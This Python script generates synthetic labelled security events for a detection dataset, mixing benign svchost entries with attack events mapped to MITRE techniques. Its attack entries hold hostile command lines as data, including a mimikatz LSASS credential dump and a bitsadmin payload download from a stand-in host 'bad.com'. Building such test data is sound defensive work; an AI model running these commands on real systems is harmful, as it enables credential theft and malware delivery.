"""
GhostRoute — Generate Enterprise Dataset Samples
=================================================
Generates representative CanonicalEvent samples representing:
  - Atomic Red Team simulations
  - CALDERA operation logs
  - EVTX ATTACK Samples
  - Sentinel & Elastic hunt events
"""

import json
from datetime import datetime, timedelta, timezone
from pathlib import Path

OUT_DIR = Path("datasets/enterprise_samples")
OUT_DIR.mkdir(parents=True, exist_ok=True)
OUT_FILE = OUT_DIR / "canonical.jsonl"

base_time = datetime(2026, 7, 15, 8, 0, 0, tzinfo=timezone.utc)

sources = [
    ("atomic_red_team", "Atomic Red Team Simulation"),
    ("caldera", "CALDERA Emulation Operation"),
    ("evtx_attack", "EVTX ATTACK Samples"),
    ("sentinel", "Microsoft Sentinel Hunt Logs"),
    ("elastic", "Elastic Security Endpoint Detection"),
]

techniques = [
    ("T1078", "Valid Accounts - Impossible Travel", "logon", "user@domain.com", "HOST-A", "impossible_travel login from IP 1.2.3.4 and 5.6.7.8"),
    ("T1047", "Windows Management Instrumentation Execution", "process_create", "admin_1", "HOST-B", "wmiprvse.exe /node:HOST-B powershell.exe -enc ..."),
    ("T1558.003", "Kerberoasting SPN Ticket Request", "kerberos_auth", "svc_account", "DC01", "kerberos ticket request 0x17 RC4 encryption"),
    ("T1003.001", "LSASS Dumping via Sekurlsa", "process_create", "attacker_2", "DC01", "mimikatz.exe sekurlsa::logonpasswords"),
    ("T1543.003", "Windows Service Creation", "service_install", "attacker_3", "HOST-C", "sc.exe create MaliciousSvc binPath= C:\\Windows\\temp\\svc.exe"),
    ("T1021.006", "WinRM Remote Command", "process_create", "attacker_4", "HOST-D", "winrs.exe -r:HOST-D cmd.exe"),
    ("T1197", "BITSAdmin Payload Transfer", "process_create", "user_normal", "HOST-E", "bitsadmin.exe /transfer myJob http://bad.com/payload.exe C:\\temp\\p.exe"),
    ("T1218.011", "Rundll32 Ordinal Execution", "process_create", "user_2", "HOST-F", "rundll32.exe malware.dll,#1"),
    ("T1105", "Certutil Base64 Decoding", "process_create", "user_3", "HOST-G", "certutil.exe -decode C:\\temp\\encoded.txt C:\\temp\\payload.exe"),
    ("T1087.002", "Domain User Discovery", "process_create", "user_4", "HOST-H", "net.exe user /domain"),
]

events = []
event_idx = 1

# Generate 300 events (225 benign background events, 75 attack events across 10 techniques)
for i in range(300):
    ts = base_time + timedelta(minutes=i * 5)
    source_type, source_desc = sources[i % len(sources)]
    is_malicious = (i % 4 == 0)  # 25% malicious

    if is_malicious:
        tech_id, tech_name, evt_type, src, dst, cmd = techniques[(i // 4) % len(techniques)]
        event_dict = {
            "event_id": f"ent-evt-{event_idx:04d}",
            "raw_event_id": f"raw-ent-{event_idx:04d}",
            "timestamp": ts.isoformat(),
            "source_type": source_type,
            "src_entity": src,
            "dst_entity": dst,
            "logon_id": f"0x{1000 + event_idx:x}",
            "process_name": cmd.split()[0] if " " in cmd else cmd,
            "parent_process": "explorer.exe",
            "command_line": cmd,
            "event_type": evt_type,
            "technique_label": tech_id,
            "extra": {
                "is_malicious": True,
                "dataset_source": source_desc,
                "technique_name": tech_name,
            },
        }
    else:
        src = f"user_{i % 10}"
        dst = f"WORKSTATION_{(i % 15) + 1}"
        event_dict = {
            "event_id": f"ent-evt-{event_idx:04d}",
            "raw_event_id": f"raw-ent-{event_idx:04d}",
            "timestamp": ts.isoformat(),
            "source_type": source_type,
            "src_entity": src,
            "dst_entity": dst,
            "logon_id": f"0x{2000 + event_idx:x}",
            "process_name": "svchost.exe",
            "parent_process": "services.exe",
            "command_line": "svchost.exe -k netsvcs",
            "event_type": "logon" if i % 2 == 0 else "process_create",
            "technique_label": None,
            "extra": {
                "is_malicious": False,
                "dataset_source": source_desc,
            },
        }

    events.append(event_dict)
    event_idx += 1

with open(OUT_FILE, "w", encoding="utf-8") as f:
    for e in events:
        f.write(json.dumps(e) + "\n")

print(f"Generated {len(events)} enterprise dataset events in {OUT_FILE}")
